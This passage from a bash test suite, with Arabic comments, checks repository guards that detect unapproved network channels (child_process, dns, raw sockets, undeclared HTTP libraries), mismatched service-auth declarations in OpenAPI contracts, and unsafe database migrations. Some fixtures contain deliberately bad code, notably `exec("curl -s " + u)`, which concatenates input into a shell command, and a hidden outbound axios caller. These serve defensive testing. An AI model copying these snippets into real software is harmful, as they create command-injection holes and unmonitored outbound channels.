    type_then_require) c='import type { AddressInfo } from "node:net"; const tls = require("tls");\nexport const dial = (a: AddressInfo) => tls.connect(a.port, "wasla-marketplace");\n' ;;
  esac
  S_G7SOCKET2_BLIND="$(_sac_g7 "g7s2_blind_$tag" "$c")"
  _sac_g7_sockets2_revert "$S_G7SOCKET2_BLIND"
  t "منطقُ CLM-0681 يُمرّرُ $tag — الثغرةُ المُعادةُ تُقاسُ (CLM-0682)" pass _sac "$S_G7SOCKET2_BLIND"
done

# ── البابُ 7-د (G-S9.19 · CLM-0683): العملياتُ الخامّ ──────────────────────
# المرحلةُ الثانيةُ من التكليف: قياسُ أنماطِ الهروبِ من الحارسِ النصّيِّ أثبتَ أنّ
# `node:child_process` (قناةُ اتصالٍ كاملةٌ عبرَ exec/spawn) و`node:dns` يمرّانِ
# بلا أيِّ بصرٍ — لا عبرَ package.json (فالبابُ 8 لا يراهما) ولا عبرَ نمطِ fetch.
# أُدمِجَا في نمطِ المقابسِ الخامّ بآليّةِ CLM-0682 نفسِها (الاستثناءُ النوعيُّ
# تعليمةً لا سطراً). القياسُ على الشجرةِ الحيّةِ: صفرُ مراجعَ تشغيليّةٍ — فلا
# استثناءَ جديداً ولا جرداً يتغيّرُ؛ والحالاتُ السالبةُ تُثبِتُ أنّ الإسقاطَ
# سببُهُ التوسعةُ وحدَها.
S_G7PROC_EXEC="$(_sac_g7 g7p_exec_runtime 'import { exec } from "node:child_process";\nexport const call = (u: string) => exec("curl -s " + u);\n')"
t "استيرادُ node:child_process التشغيليُّ بلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · CLM-0683)" fail _sac "$S_G7PROC_EXEC"
S_G7PROC_DNS="$(_sac_g7 g7p_dns_require 'const dns = require("dns");\nexport const lookup = (h: string) => dns.lookup(h);\n')"
t "require(\"dns\") بلا بادئةٍ وبلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · CLM-0683)" fail _sac "$S_G7PROC_DNS"
S_G7PROC_DYN="$(_sac_g7 g7p_cp_dynamic 'export const call = async (u: string) => (await import("node:child_process")).exec("curl -s " + u);\n')"
t "استيرادُ node:child_process الديناميكيُّ بلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · CLM-0683)" fail _sac "$S_G7PROC_DYN"
S_G7PROC_CMT="$(_sac_g7 g7p_cp_comment 'import { exec } from "node:child_process"; // import type\nexport const call = (u: string) => exec("curl -s " + u);\n')"
t "تعليقُ // import type على استيرادِ child_process تشغيليٍّ لا يُستثنى (CLM-0683)" fail _sac "$S_G7PROC_CMT"
# تحكّمٌ موجبٌ: الاستيرادُ النوعيُّ المُمحى ترجمةً لا يُحصى — بآليّةِ CLM-0682
# نفسِها على الوحداتِ الجديدةِ.
S_G7PROC_TYPEONLY="$(_sac_g7 g7p_cp_typeonly 'import type { ExecOptions } from "node:child_process";\nexport const opts = (o: ExecOptions) => o;\n')"
t "الاستيرادُ النوعيُّ لـchild_process لا يُحصى فيمرّ (G-S9.19 · CLM-0683)" pass _sac "$S_G7PROC_TYPEONLY"
# الطفرةُ الحاكمةُ: حذفُ بابِ 7-د (بينَ العلامتَينِ) يُعيدُ العمى فتمرُّ القناةُ
# عبرَ child_process — برهانٌ بأنّ إسقاطَها سببُهُ البابُ وحدَهُ (تحكيمٌ سلبيٌّ).
# (نفسُ حارسِ حذفِ البابِ من حالاتِ CLM-0681: _sac_g7_sockets_revert)
for tag in exec_runtime cp_dynamic; do
  case $tag in
    exec_runtime) c='import { exec } from "node:child_process";\nexport const call = (u: string) => exec("curl -s " + u);\n' ;;
    cp_dynamic) c='export const call = async (u: string) => (await import("node:child_process")).exec("curl -s " + u);\n' ;;
  esac
  S_G7PROC_BLIND="$(_sac_g7 "g7p_blind_$tag" "$c")"
  _sac_g7_sockets_revert "$S_G7PROC_BLIND"
  t "حذفُ بابِ 7-د يُمرّرُ العمليّةَ الخامَّ $tag — العمى المُعادُ يُقاسُ (CLM-0683)" pass _sac "$S_G7PROC_BLIND"
done

# ── البابُ 8: قُفلُ أغلفةِ النداءِ ─────────────────────────────────────────────
# ولمَ هذا البابُ: البابُ 7 يقيسُ `fetch(` وحدَهُ، فمكتبةُ نداءٍ جديدةٌ تُعمِيهِ
# **بصمتٍ وتُبقِيهِ أخضرَ** — عمىً يُولَدُ أخضرَ. فالقُفلُ بالرفضِ افتراضاً،
# والإعلانُ الصادقُ يُوسِّعُ جردَ البابِ 7 ليشملَ مُستورِدي المكتبةِ.
_sac_add_dep() { # _sac_add_dep <root> <pkg>
  python3 -c 'import json,sys,pathlib; p=pathlib.Path(sys.argv[1])/"package.json"; d=json.loads(p.read_text()); d.setdefault("dependencies",{})[sys.argv[2]]="^1.0.0"; p.write_text(json.dumps(d))' "$1" "$2"
}
_sac_declare_wrapper() { # _sac_declare_wrapper <root> <row>
  python3 -c 'import sys,pathlib; m=pathlib.Path(sys.argv[1])/"docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"; s=m.read_text(); old="| — | لا مكتبةَ نداءٍ في الجذرِ الصناعيِّ. | — |"; assert s.count(old)==1; m.write_text(s.replace(old, sys.argv[2]))' "$1" "$2"
}

S_W1="$(_sac_root w_undeclared)"
_sac_add_dep "$S_W1" axios
t "البابُ 8: مكتبةُ نداءٍ في package.json بلا إعلانٍ تُسقِط" fail _sac "$S_W1"

S_W2="$(_sac_root w_declared)"
_sac_add_dep "$S_W2" axios
_sac_declare_wrapper "$S_W2" '| `axios` | سببٌ صناعيٌّ مُعلَنٌ. | لا مستورِدَ |'
t "البابُ 8: المكتبةُ المُعلَنةُ بسببِها تمرُّ" pass _sac "$S_W2"

S_W3="$(_sac_root w_dead)"
_sac_declare_wrapper "$S_W3" '| `undici` | إعلانٌ ميتٌ: لا وجودَ لها في أيِّ package.json. | — |'
t "البابُ 8: إعلانُ مكتبةٍ لا وجودَ لها (إعلانٌ ميتٌ) يُسقِط" fail _sac "$S_W3"

S_W4="$(_sac_root w_noblock)"
python3 -c 'import sys,pathlib,re; m=pathlib.Path(sys.argv[1])/"docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"; s=re.sub(r"<!-- http-wrappers:begin -->.*?<!-- http-wrappers:end -->","",m.read_text(),flags=re.S); m.write_text(s)' "$S_W4"
t "البابُ 8: حذفُ كتلةِ الأغلفةِ يُسقِط" fail _sac "$S_W4"

# والإعلانُ يُوسِّعُ جردَ البابِ 7: مستورِدُ المكتبةِ المُعلَنةِ يُحاسَبُ مُنادياً
S_W5="$(_sac_root w_importer)"
_sac_add_dep "$S_W5" axios
_sac_declare_wrapper "$S_W5" '| `axios` | سببٌ صناعيٌّ مُعلَنٌ. | مستورِدٌ واحدٌ |'
printf "import axios from 'axios';\nexport const go = () => axios.post('http://x');\n" \
  > "$S_W5/services/dispatch/src/sneaky-caller.ts"
t "البابُ 8: مستورِدُ مكتبةٍ مُعلَنةٍ يدخلُ جردَ البابِ 7 فيُسقِطُ إن لم يُعلَنْ" fail _sac "$S_W5"

# ── البابُ 9: العقدُ المنشورُ لا يكذبُ على مُصادقةٍ مفروضةٍ (M0-36) ───────────
# العيبُ المقيسُ الذي أُنشئَ لهُ البابُ: ثمانيةُ حدودٍ تفرضُ الهويّةَ و**صفرُ**
# عقودٍ منشورةٍ تُعلِنُها. والحارسُ لا يدَّعي إصلاحَ ذلكَ (مِلكُ `M1-06`)، بل
# يُجمِّدُ الدَّينَ: لا ينمو بصمتٍ، ولا يبقى الجردُ بعدَ العلاجِ، ولا يُوعَدُ
# بأمنٍ كاذبٍ. وكلُّ حالةٍ أدناهُ تُطفِّرُ اتّجاهاً واحداً وحدَه.
_sac_debt_del_row() { # _sac_debt_del_row <root> <svc>
  python3 -c 'import sys,pathlib,re; m=pathlib.Path(sys.argv[1])/"docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"; s=m.read_text(); n=re.sub(r"^\| `"+sys.argv[2]+r"` \|.*\n","",s,flags=re.M); assert n!=s; m.write_text(n)' "$1" "$2"
}
_sac_debt_add_row() { # _sac_debt_add_row <root> <row>
  python3 -c 'import sys,pathlib; m=pathlib.Path(sys.argv[1])/"docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"; s=m.read_text(); old="<!-- contract-auth-debt:end -->"; assert s.count(old)==1; m.write_text(s.replace(old, sys.argv[2]+"\n"+old))' "$1" "$2"
}
_sac_declare_contract() { # _sac_declare_contract <root> <contract-path> <header>
  printf 'openapi: 3.1.0\ncomponents:\n  securitySchemes:\n    ServiceIdentity:\n      type: apiKey\n      in: header\n      name: %s\n' "$3" > "$1/$2"
}

S_D_OK="$(_sac_root d_ok)"
t "البابُ 9: حدٌّ مفروضٌ وعقدُهُ لا يُعلِنُ واسمُهُ في الجردِ بمرجعِه يمرّ" pass _sac "$S_D_OK"

# 1) الدَّينُ لا ينمو بصمتٍ: حدٌّ مفروضٌ لا يُعلِنُ عقدُهُ ولا اسمُهُ في الجردِ
S_D_GROW="$(_sac_root d_grow)"
_sac_debt_del_row "$S_D_GROW" matching
t "البابُ 9: حدٌّ مفروضٌ بعقدٍ ينفي المُصادقةَ بلا إعلانٍ في الجردِ يُسقِط" fail _sac "$S_D_GROW"

# 2) الجردُ لا يتقادمُ: العقدُ صارَ يُعلِنُ والاسمُ باقٍ (إعلانٌ ميتٌ)
S_D_DEAD="$(_sac_root d_dead)"
_sac_declare_contract "$S_D_DEAD" services/matching/contracts/api.openapi.yml x-wasla-service-auth
t "البابُ 9: عقدٌ صارَ يُعلِنُ واسمُهُ باقٍ في الجردِ يُسقِط (إعلانٌ ميتٌ)" fail _sac "$S_D_DEAD"

# 3) ومسارُ العلاجِ الصحيحُ يمرُّ: العقدُ يُعلِنُ بالترويسةِ المفروضةِ والاسمُ خرجَ
S_D_FIXED="$(_sac_root d_fixed)"
_sac_declare_contract "$S_D_FIXED" services/matching/contracts/api.openapi.yml x-wasla-service-auth
_sac_debt_del_row "$S_D_FIXED" matching
t "البابُ 9: عقدٌ يُعلِنُ بالترويسةِ المفروضةِ وقد خرجَ من الجردِ يمرّ" pass _sac "$S_D_FIXED"

# 4) والترويسةُ مصدرُها الشفرةُ: عقدٌ يُعلِنُ ترويسةً غيرَ المفروضةِ يُرَدُّ
S_D_HDR="$(_sac_root d_header)"
_sac_declare_contract "$S_D_HDR" services/matching/contracts/api.openapi.yml authorization
_sac_debt_del_row "$S_D_HDR" matching
t "البابُ 9: عقدٌ يُعلِنُ مُصادقةً بترويسةٍ غيرِ المفروضةِ يُسقِط" fail _sac "$S_D_HDR"

# 5) الاتّجاهُ الأخطرُ: عقدُ حدٍّ غيرِ مفروضٍ يدَّعي مُصادقةً — ولا استثناءَ له
S_D_FALSE="$(_sac_root d_false)"
mkdir -p "$S_D_FALSE/services/dispatch/contracts"
_sac_declare_contract "$S_D_FALSE" services/dispatch/contracts/api.openapi.yml x-wasla-service-auth
t "البابُ 9: عقدٌ يدَّعي مُصادقةً ولا إنفاذَ لها في شفرةِ حدِّه يُسقِط" fail _sac "$S_D_FALSE"

# 6) جردٌ متقادمٌ: اسمٌ لحدٍّ لا يُعلِنُ السّجلُّ إنفاذَه
S_D_STALE="$(_sac_root d_stale)"
_sac_debt_add_row "$S_D_STALE" '| `dispatch` | 3 | `M1-06` |'
t "البابُ 9: اسمٌ في الجردِ لحدٍّ غيرِ مفروضٍ يُسقِط (جردٌ متقادمٌ)" fail _sac "$S_D_STALE"

# 7) صفٌّ بلا مرجعِ البوّابةِ المالكةِ: دَينٌ بلا مالكٍ ليسَ إعلاناً
S_D_NOREF="$(_sac_root d_noref)"
_sac_debt_del_row "$S_D_NOREF" matching
_sac_debt_add_row "$S_D_NOREF" '| `matching` | 2 | لاحقاً |'
t "البابُ 9: صفُّ دَينٍ بلا مرجعِ M1-06 يُسقِط" fail _sac "$S_D_NOREF"

# 8) وحذفُ كتلةِ الجردِ لا يُسكِتُ البابَ: الغيابُ إخفاقٌ لا مرورٌ
S_D_NOBLK="$(_sac_root d_noblock)"
python3 -c 'import sys,pathlib,re; m=pathlib.Path(sys.argv[1])/"docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"; m.write_text(re.sub(r"<!-- contract-auth-debt:begin -->.*?<!-- contract-auth-debt:end -->","",m.read_text(),flags=re.S))' "$S_D_NOBLK"
t "البابُ 9: حذفُ كتلةِ جردِ الدَّينِ يُسقِط" fail _sac "$S_D_NOBLK"

# 9) حدٌّ مفروضٌ بلا عقدٍ منشورٍ أصلاً: لا يُقاسُ إعلانُ ما لا يوجدُ
S_D_NOCON="$(_sac_root d_nocontract)"
rm -f "$S_D_NOCON/services/matching/contracts/api.openapi.yml"
t "البابُ 9: حدٌّ مفروضٌ بلا عقدٍ منشورٍ في موضعِه يُسقِط" fail _sac "$S_D_NOCON"

# 10) وموضعُ الترويسةِ نفسُهُ محروسٌ: حارسٌ يقيسُ موضعاً هُجِرَ يُسقِطُ نفسَه
S_D_NOHDR="$(_sac_root d_noheader)"
rm -f "$S_D_NOHDR/packages/service-auth/src/http.ts"
t "البابُ 9: غيابُ مصدرِ اسمِ الترويسةِ يُسقِط (لا قياسَ على موضعٍ مهجورٍ)" fail _sac "$S_D_NOHDR"

# 11-15) البابُ 9-هـ (CLM-0679 · RISK-0041 · مراجعةُ #820): العملياتُ لا العقدُ وحده
# K2 وK3 اللتانِ قاستهُما المراجعةُ: فتحُ عمليةٍ مؤمَّنةٍ بصمتٍ، وإسقاطُ 401/403 من
# توثيقِها — والاتّجاهُ الثالثُ: وعدُ أمنٍ كاذبٌ (الشفرةُ OPEN والعقدُ يُؤمّنُ).
_sac_9e() { # _sac_9e <tag> <candidates-yaml>
  local R="$(_sac_root "$1")"
  # عقدُ الحالةِ يُعلِنُ المُصادقةَ صريحاً — فلا يصحُّ بقاءُ الحدِّ في جردِ الدَّينِ
  python3 - "$R" <<'PY'
import sys, pathlib
f = pathlib.Path(sys.argv[1]) / "docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t = f.read_text()
f.write_text(t.replace("| `matching` | 2 | `M1-06` |", "| — | 0 | — |"))
PY
  cat > "$R/services/matching/src/http/app.ts" <<'TS'
registerServiceIdentity(app, wiring);
app.get("/health", { config: OPEN }, async () => ({ status: "ok" }));
TS
  cat > "$R/services/matching/contracts/api.openapi.yml" <<YML
openapi: 3.1.0
components:
  securitySchemes:
    ServiceIdentity:
      type: apiKey
      in: header
      name: x-wasla-service-auth
paths:
  /health:
    get:
      security: []
      responses:
        '200': { description: ok }
  /matching/candidates:
    post:
$2
YML
  printf '%s\n' "$R"
}

S_9E_OK="$(_sac_9e 9e_ok "      security:
        - ServiceIdentity: [matching:evaluate]
      responses:
        '200': { description: ok }
        '401': { description: unauthorized }
        '403': { description: forbidden }")"
t "البابُ 9-هـ: عمليّةٌ مؤمَّنةٌ موثَّقةُ 401/403 ومسارٌ عامٌّ يُطابِقُ OPEN في الشفرةِ يمرّ" pass _sac "$S_9E_OK"

S_9E_K2="$(_sac_9e 9e_k2 "      security: []
      responses:
        '200': { description: ok }
        '401': { description: unauthorized }
        '403': { description: forbidden }")"
t "البابُ 9-هـ: عمليّةٌ مؤمَّنةٌ تُفتَحُ بصمتٍ (security: []) تُسقَط (K2)" fail _sac "$S_9E_K2"

S_9E_K3="$(_sac_9e 9e_k3 "      security:
        - ServiceIdentity: [matching:evaluate]
      responses:
        '200': { description: ok }
        '403': { description: forbidden }")"
t "البابُ 9-هـ: عمليّةٌ مؤمَّنةٌ بلا 401 موثَّقةٍ تُسقَط (K3)" fail _sac "$S_9E_K3"

S_9E_403="$(_sac_9e 9e_403 "      security:
        - ServiceIdentity: [matching:evaluate]
      responses:
        '200': { description: ok }
        '401': { description: unauthorized }")"
t "البابُ 9-هـ: عمليّةٌ بصلاحيةٍ بلا 403 موثَّقةٍ تُسقَط" fail _sac "$S_9E_403"

S_9E_FP="$(_sac_9e 9e_fp "      security:
        - ServiceIdentity: [matching:evaluate]
      responses:
        '200': { description: ok }
        '401': { description: unauthorized }
        '403': { description: forbidden }")"
python3 - "$S_9E_FP" <<'PY'
import sys, yaml, pathlib
f = pathlib.Path(sys.argv[1]) / "services/matching/contracts/api.openapi.yml"
spec = yaml.safe_load(f.read_text())
del spec["paths"]["/health"]["get"]["security"]
f.write_text(yaml.safe_dump(spec, allow_unicode=True))
PY
t "البابُ 9-هـ: الشفرةُ تُعلِنُ OPEN والعقدُ يُؤمّنُ المسارَ (وعدُ أمنٍ كاذبٌ) يُسقَط" fail _sac "$S_9E_FP"

# اختباراتُ طفرةٍ للبابِ 9-هـ: كلُّ فرعٍ من الحارسِ ضروريٌّ لصيدِ حالتِهِ —
# تُحيَّدُ الفروعُ واحدةً فواحدةً في نسخةِ الحارسِ داخلَ الجذرِ الصناعيِّ، فيجبُ
# أن يمرَّ العيبُ تحتَ الحارسِ المُطفَّرِ (لو رُفضَ فالطفرةُ لم تُحيِّد شيئاً).
_sac_9e_mut() { # _sac_9e_mut <tag> <old> <new> <candidates-yaml>
  local R
  R="$(_sac_9e "$1" "$4")"
  python3 - "$R" "$2" "$3" <<'PY'
import sys, pathlib
q = pathlib.Path(sys.argv[1]) / "scripts/checks/validate-service-auth-coverage.sh"
s = q.read_text(encoding="utf-8")
old, new = sys.argv[2], sys.argv[3]
assert old in s, "mutation anchor not found: " + old
q.write_text(s.replace(old, new, 1), encoding="utf-8")
PY
  bash "$R/scripts/checks/validate-service-auth-coverage.sh"
}

_9E_SEC="      security:
        - ServiceIdentity: [matching:evaluate]
      responses:
        '200': { description: ok }
        '401': { description: unauthorized }
        '403': { description: forbidden }"
t "طفرةُ 9-هـ (فرعُ K2): حارسٌ بلا فحصِ الفتحِ الصامتِ يمرُّ بالعيبِ — فالفرعُ ضروريٌّ" pass _sac_9e_mut 9e_mut_k2 'if (method.upper(), path) not in code_open:' 'if False:' "      security: []
      responses:
        '200': { description: ok }
        '401': { description: unauthorized }
        '403': { description: forbidden }"
t "طفرةُ 9-هـ (فرعُ K3/401): حارسٌ بلا فحصِ 401 يمرُّ بالعيبِ" pass _sac_9e_mut 9e_mut_k3 'if "401" not in resp:' 'if False:' "      security:
        - ServiceIdentity: [matching:evaluate]
      responses:
        '200': { description: ok }
        '403': { description: forbidden }"
t "طفرةُ 9-هـ (فرعُ 403): حارسٌ بلا فحصِ 403 يمرُّ بالعيبِ" pass _sac_9e_mut 9e_mut_403 'if scoped and "403" not in resp:' 'if False:' "      security:
        - ServiceIdentity: [matching:evaluate]
      responses:
        '200': { description: ok }
        '401': { description: unauthorized }"
t "طفرةُ 9-هـ (فرعُ الوعدِ الكاذبِ): حارسٌ لا يُقابِلُ OPEN في الشفرةِ يمرُّ بالعيبِ" pass _sac_9e_mut 9e_mut_fp 'elif (method.upper(), path) in code_open:' 'elif False:' "$_9E_SEC"
t "طفرةُ 9-هـ (رؤيةُ components.securitySchemes): حارسٌ لا يرى الأمنَ تحتَ components يتخطّى العقودَ المؤمَّنةَ كلَّها" pass _sac_9e_mut 9e_mut_comps 'comps.get("securitySchemes") or spec.get("security")' 'spec.get("security")' "$_9E_SEC"



printf '\n\033[1m[ح] حارسُ الترحيلاتِ المولَّدةِ العكوسةِ (M0-23 · فحصُ 13)\033[0m\n'
# الحارسُ يقيسُ على **المنتظِمين** (مَن له journal) وحدَهم — فالتطبيقُ تدريجيٌّ
# (ADR-024 §2.4) — وكلُّ حالةٍ هنا تُثبِتُ باباً بذاتِه: رفيقُ الترجعِ · اليتيمُ ·
# الترجعُ المُزوَّرُ · إعلانُ عدمِ العكسيّةِ · وفحصُ الدفعةِ بمراجعَ git.
MIG_SRC="$REPO_ROOT/scripts/checks/validate-migrations.sh"

_mig_root() { # _mig_root <tag>
  local R="/tmp/gov_mig_$1"
  rm -rf "$R"
  mkdir -p "$R/scripts/checks" "$R/services/svc-a/drizzle/meta" "$R/services/svc-b/src/db"
  cp "$MIG_SRC" "$R/scripts/checks/"
  printf '{"version":"7","dialect":"postgresql","entries":[{"idx":0,"version":"7","when":1,"tag":"0000_base"}]}\n' \
    > "$R/services/svc-a/drizzle/meta/_journal.json"
  printf 'CREATE TABLE t1 (id uuid PRIMARY KEY);\n' > "$R/services/svc-a/drizzle/0000_base.sql"
  printf 'DROP TABLE IF EXISTS t1;\n' > "$R/services/svc-a/drizzle/0000_base.down.sql"
  printf 'export const x = 1;\n' > "$R/services/svc-b/src/db/schema.ts"
  printf '%s\n' "$R"
}

_mig() { bash "$1/scripts/checks/validate-migrations.sh"; }

M_OK="$(_mig_root ok)"
t "خدمةٌ منتظمةٌ: journal وترحيلٌ ورفيقُ ترجعٍ يمرّ" pass _mig "$M_OK"

# البابُ 1: ترحيلٌ بلا رفيقِ ترجعٍ — العيبُ الذي أُنشئَ الحارسُ له
M_NODOWN="$(_mig_root nodown)"; rm "$M_NODOWN/services/svc-a/drizzle/0000_base.down.sql"
t "ترحيلٌ بلا رفيقِ ترجعٍ يُسقِط (ADR-024 §2.2)" fail _mig "$M_NODOWN"

# ترحيلٌ في الـjournal بلا ملفٍّ أصلاً
M_NOFILE="$(_mig_root nofile)"; rm "$M_NOFILE/services/svc-a/drizzle/0000_base.sql"
t "tag في الـjournal بلا ملفٍّ يُسقِط" fail _mig "$M_NOFILE"

# ملفٌّ يتيمٌ خارجَ الـjournal
M_ORPHAN="$(_mig_root orphan)"; printf 'CREATE TABLE t2 (id int);\n' > "$M_ORPHAN/services/svc-a/drizzle/0001_orphan.sql"
t "ملفُّ ترحيلٍ يتيمٌ خارجَ الـjournal يُسقِط" fail _mig "$M_ORPHAN"

# البابُ 3: الترجعُ المُزوَّرُ — ملفٌّ من تعليقاتٍ خالصةٍ
M_FAKE="$(_mig_root fake)"; printf -- '-- ترجعٌ مُزوَّرٌ\n-- لا عبارةَ فيه\n' > "$M_FAKE/services/svc-a/drizzle/0000_base.down.sql"
t "رفيقُ ترجعٍ من تعليقاتٍ خالصةٍ (مُزوَّرٌ) يُسقِط" fail _mig "$M_FAKE"

# journal بلا أيةِ ترحيلاتٍ
M_EMPTY="$(_mig_root empty)"; printf '{"version":"7","dialect":"postgresql","entries":[]}\n' \
  > "$M_EMPTY/services/svc-a/drizzle/meta/_journal.json"; rm "$M_EMPTY/services/svc-a/drizzle/0000_base.sql" "$M_EMPTY/services/svc-a/drizzle/0000_base.down.sql"
t "journal فارغُ الترحيلاتِ يُسقِط" fail _mig "$M_EMPTY"

# علامةُ عدمِ العكسيّةِ: إعلانٌ صريحٌ يُعفي من الرفيق — لا down مُزوَّراً
M_IRREV="$(_mig_root irrev)"; rm "$M_IRREV/services/svc-a/drizzle/0000_base.down.sql"
sed -i '1i -- غير عكوس: حذفُ عمودٍ بلا مصدرَ — بقرارِ مالكٍ مُسجَّلٍ في TASK_LOG' \
  "$M_IRREV/services/svc-a/drizzle/0000_base.sql"
t "علامةُ «غير عكوس» تُعفي من الرفيق وتُعلَن" pass _mig "$M_IRREV"

# البابُ 2: فحصُ الدفعةِ — يحتاجُ git حقيقيّاً في اللقطةِ
M_DIFF="$(_mig_root diff)"
( cd "$M_DIFF" && git init -q -b main && git config user.email t@t.t && git config user.name t \
  && git add -A && git commit -qm base )
mkdir -p "$M_DIFF/services/svc-a/src/infrastructure/drizzle"
printf 'export const schema = 2;\n' > "$M_DIFF/services/svc-a/src/infrastructure/drizzle/schema.ts"
( cd "$M_DIFF" && git add -A && git commit -qm "schema change without migration" )
t "تغييرُ مخطَّطٍ في منتظِمةٍ بلا ترحيلٍ جديدٍ (بمراجعَ git) يُسقِط" fail \
  bash -c 'cd "$0" && bash scripts/checks/validate-migrations.sh HEAD~1 HEAD' "$M_DIFF"

# وغيرُ المنتظِمةِ: إعلانٌ لا رفضٌ — الموجاتُ القادمةُ تعالجُها (§2.4)
M_DIFF2="$(_mig_root diff2)"
( cd "$M_DIFF2" && git init -q -b main && git config user.email t@t.t && git config user.name t \
  && git add -A && git commit -qm base )
printf 'export const schema2 = 2;\n' >> "$M_DIFF2/services/svc-b/src/db/schema.ts"
( cd "$M_DIFF2" && git add -A && git commit -qm "unenrolled schema change" )
t "تغييرُ مخططٍ في غيرِ منتظِمةٍ يمرّ (تدرُّجٌ معلنٌ لا رفضٌ)" pass \
  bash -c 'cd "$0" && bash scripts/checks/validate-migrations.sh HEAD~1 HEAD' "$M_DIFF2"

# ── البابُ 4: برهانُ الترقيةِ على قاعدةٍ مأهولةٍ (M0-34 · RISK-0020) ──────
# **العطبُ المقيسُ لا المُتخيَّلُ:** `ALTER TABLE … ADD COLUMN c … NOT NULL` تنجحُ
# في قاعدةٍ فارغةٍ وتسقطُ بـ`23502` في قاعدةٍ فيها صفٌّ واحدٌ. وقد أصدرَها
# `drizzle-kit` فعلاً في `services/delivery/drizzle/0001_idempotency_key_lifetime.sql`
# (رأسُ الملفِّ يشهدُ)، فنجا المستودعُ بمراجعةٍ يدويّةٍ وحدَها. والأبوابُ 1 و3
# تقيسُ **وجودَ** ملفاتٍ لا **سلامةَ ترقيةٍ** — فما كانَ يراهُ حارسٌ.
#
# **ولمَ حالاتُ طفرةٍ لا تشغيلٌ للحارسِ وحدَه:** حارسٌ يمرُّ على مستودعٍ سليمٍ
# لا يُثبِتُ أنّهُ يرفضُ شيئاً. فكلُّ حالةٍ أدناهُ تُدخِلُ العطبَ عمداً وتطلبُ
# الرفضَ، وتُقابِلُها حالةٌ سليمةٌ تطلبُ القبولَ — وإلّا كانَ «الحارسُ» ثابتَ
# الجوابِ لا حَكَماً.

# يُضافُ ترحيلٌ غيرُ أساسٍ إلى لقطةٍ: هوَ ما يُفعِّلُ البابَ الرابعَ أصلاً.
_mig_add_nonbase() { # _mig_add_nonbase <root> <tag> <up-sql>
  local R="$1" TAG="$2" SQL="$3"
  python3 - "$R/services/svc-a/drizzle/meta/_journal.json" "$TAG" <<'PYJ'
import json, sys
p, tag = sys.argv[1], sys.argv[2]
j = json.load(open(p))
j["entries"].append({"idx": len(j["entries"]), "version": "7", "when": 2, "tag": tag})
json.dump(j, open(p, "w"))
PYJ
  printf '%s\n' "$SQL" > "$R/services/svc-a/drizzle/$TAG.sql"
  printf 'ALTER TABLE t1 DROP COLUMN IF EXISTS c;\n' > "$R/services/svc-a/drizzle/$TAG.down.sql"
}

# البرهانُ يُكتَبُ ملفاً حقيقيّاً تحتَ src — فالحارسُ يبحثُ حيثُ يعيشُ البرهانُ.
# وبعدَ البابِ 4-ج لا يكفي تعليقٌ: فالنموذجُ الصناعيُّ هنا يحملُ ما يُلزِمُ بهِ
# البابُ حاملَ العلامةِ — دعوى تشغيلٍ · زرعُ صفٍّ · قراءةُ الـjournal — كي تقيسَ
# حالاتُ الطفرةِ **غيابَ واحدةٍ** لا غيابَ الملفِّ كلِّهِ.
_mig_add_proof() { # _mig_add_proof <root> <declaration> [<file-name>]
  local R="$1" DECL="$2" NAME="${3:-upgrade.integration.test.ts}"
  mkdir -p "$R/services/svc-a/src/__tests__"
  cat > "$R/services/svc-a/src/__tests__/$NAME" <<PROOF
/** @wasla-upgrade-proof: $DECL */
const journal = JSON.parse(await readFile("drizzle/meta/_journal.json", "utf8"));
describe.skipIf(!process.env.DATABASE_URL)("برهانٌ صناعيٌّ", () => {
  it("الصفُّ المزروعُ ينجو الترقيةَ", async () => {
    await db.query(\`INSERT INTO t1 (c) VALUES ('x')\`);
    expect(journal.entries.length).toBeGreaterThan(0);
  });
});
PROOF
}

# ومُبضِعٌ يحذفُ سطراً واحداً من البرهانِ الصناعيِّ: كلُّ طفرةٍ تنزعُ شرطاً
# واحداً من الخمسِ لتُقاسَ وحدَها لا مُجتمِعةً.
_mig_proof_strip() { # _mig_proof_strip <root> <bash-regex-of-line-to-drop>
  local F="$1/services/svc-a/src/__tests__/upgrade.integration.test.ts"
  grep -vE "$2" "$F" > "$F.tmp" && mv "$F.tmp" "$F"
}

SAFE_ADD='ALTER TABLE t1 ADD COLUMN c timestamptz;'
UNSAFE_ADD='ALTER TABLE t1 ADD COLUMN c timestamptz NOT NULL;'

M_U1="$(_mig_root u1)"; _mig_add_nonbase "$M_U1" 0001_x "$SAFE_ADD"
t "ترحيلٌ غيرُ أساسٍ بلا برهانِ ترقيةٍ يُسقِط (M0-34)" fail _mig "$M_U1"

M_U2="$(_mig_root u2)"; _mig_add_nonbase "$M_U2" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_U2" all-non-baseline
t "برهانُ ترقيةٍ يُعلِنُ «all-non-baseline» يُمرِّرُ" pass _mig "$M_U2"

M_U3="$(_mig_root u3)"; _mig_add_nonbase "$M_U3" 0001_x "$SAFE_ADD"
_mig_add_nonbase "$M_U3" 0002_y "$SAFE_ADD"
_mig_add_proof "$M_U3" tags=0001_x
t "تغطيةٌ مُجزَّأةٌ تترُكُ ترحيلاً غيرَ مُغطًّى تُسقِط" fail _mig "$M_U3"

M_U4="$(_mig_root u4)"; _mig_add_nonbase "$M_U4" 0001_x "$SAFE_ADD"
_mig_add_nonbase "$M_U4" 0002_y "$SAFE_ADD"
_mig_add_proof "$M_U4" tags=0001_x,0002_y
t "تغطيةٌ مُجزَّأةٌ تستوعبُ كلَّ ترحيلٍ غيرِ أساسٍ تُمرِّرُ" pass _mig "$M_U4"

M_U5="$(_mig_root u5)"; _mig_add_nonbase "$M_U5" 0001_x "$SAFE_ADD"
_mig_add_proof "$M_U5" شيءٌ-غيرُ-معروفٍ
t "علامةُ برهانٍ بإعلانِ تغطيةٍ غيرِ صالحٍ تُسقِط" fail _mig "$M_U5"

M_U6="$(_mig_root u6)"; _mig_add_nonbase "$M_U6" 0001_x "$UNSAFE_ADD"
_mig_add_proof "$M_U6" all-non-baseline
t "«ADD COLUMN … NOT NULL» بلا DEFAULT تُسقِط ولو حضرَ البرهانُ (23502)" fail _mig "$M_U6"

M_U7="$(_mig_root u7)"
